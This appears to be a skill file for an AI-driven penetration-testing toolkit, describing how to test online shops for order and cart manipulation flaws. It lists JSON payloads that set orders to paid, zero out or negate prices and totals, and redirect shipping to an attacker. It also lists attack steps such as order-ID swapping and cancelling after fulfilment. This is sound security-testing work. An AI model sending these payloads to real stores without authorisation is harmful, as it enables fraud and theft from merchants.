---
skill: order-manipulation
name: Order Manipulation (Consolidator)
version: 1.0.0
category: logic
severity: high
owasp: [A04:2021]
cwe: [CWE-840]
tags: [vapt, logic, order, consolidator]
mcp_tools: [send_http1_request, get_proxy_history]
inputs: [target, endpoints]
outputs: [findings.json, evidence/]
---
# Order Manipulation (Consolidator)

## Purpose
Consolidator — **load `99` first**. Taxonomy entry for order / cart
manipulation.

## Cross-refs
- **`99-business-logic-vulnerabilities`** — **primary**
- `52-horizontal-privilege-escalation` — order IDOR
- `98-race-conditions` — order race

## Top payloads (subset of 99)
```json
{"status": "completed"}
{"status": "shipped"}
{"status": "paid"}
{"items": [{"id": 1, "price": 0.01}]}
{"items": [{"id": 1, "quantity": -1}]}
{"items": [{"id": 1, "price": 100}, {"id": 2, "price": 0}]}
{"total": 0}
{"total": -100}
{"shipping": 0}
{"shipping_address": "attacker"}
```

**Attack vectors**
- Add item, then modify order (status, items, price).
- Order ID swap (create order A, modify to order B — cross-ref `52`).
- Add 0-price item, high-qty.
- Shipping address swap (ship to attacker).
- Order total manipulation.
- Cancel-after-fulfillment.
- Reorder with refunded payment.

## Confirmed when
- Order modified after creation (status / items / price)
- Order swapped (IDOR)
- Shipping address redirected

## Card
```markdown
---
skill: order-manipulation
card: true
full: full/146-order-manipulation.md
severity: high
---
# Order Manipulation — Card

## Purpose
Modify order post-creation. Cross-ref `99`.

## Load when
- Order creation / update / cancel endpoint

## Top payloads
`{"status":"paid"}`, `{"items":[{"id":1,"price":0.01}]}`,
`{"total":0}`, `{"shipping_address":"attacker"}`

## Confirmed when
- Order modified after creation
- Total / items / address changed

## Cross-refs
- **99 business logic** (primary)
- 52 IDOR · 98 race
```